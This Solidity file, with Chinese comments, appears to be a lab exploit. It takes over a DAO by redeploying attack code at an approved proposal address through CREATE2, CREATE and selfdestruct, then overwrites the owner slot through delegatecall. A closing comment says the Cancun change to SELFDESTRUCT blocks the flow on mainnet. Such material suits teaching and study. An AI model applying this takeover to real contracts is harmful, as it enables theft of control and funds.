// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "./Vulnerable.sol";

contract Attack {
    event Log(string message);

    // 恰好与 DAO 的第一个状态变量 owner 使用相同的存储槽，所以执行 delegatecall 后可以覆盖 DAO 的 owner。
    address public owner;

    function executeProposal() external {
        emit Log("Executed code not approved by DAO :)");
        // 将DAO的owner设置为攻击者
        owner = msg.sender;
    }
}

contract DeployerDeployer {
    event Log(address addr);

    // 使用Create2部署 Deployer合约
    function deploy() external {
        bytes32 salt = keccak256(abi.encode(uint256(123)));
        address addr = address(new Deployer{salt: salt}());
        emit Log(addr);
    }
}

contract Deployer {
    event Log(address addr);

    // 使用Create部署 deployProposal合约
    function deployProposal() external {
        address addr = address(new Proposal());
        emit Log(addr);
    }

    // 使用Create部署 deployAttack合约
    function deployAttack() external {
        address addr = address(new Attack());
        emit Log(addr);
    }

    function Kill() external {
        // 自毁并将所有的ether发送至黑洞地址
        selfdestruct(payable(address(0)));
    }
}

/* 在Cancun-Deneb 升级（2023年）之后，引入了 EIP-6780，它改变了 SELFDESTRUCT 的行为。
    contract SelfDestructChange {
        // 旧行为：完全销毁合约
        function oldSelfDestruct() external {
            // 1. 删除代码
            // 2. 清空存储
            // 3. 转移余额
            // 4. 重置nonce
            selfdestruct(payable(msg.sender));
        }
        
        // 新行为：仅转移余额
        function newSelfDestruct() external {
            // 仅：
            // 1. 转移余额到指定地址
            // 合约代码、存储、nonce都保留
            // 地址无法重用
            selfdestruct(payable(msg.sender));
        }
    }

所以，你这个案例中 Deployer 和 Proposal 是分开交易部署的，之后再调用 selfdestruct()，在 Cancun 之后的以太坊主网上就不能按照旧行为删除合约。
这意味着你的历史攻击流程不能直接在 Cancun 之后的主网上复现。
*/
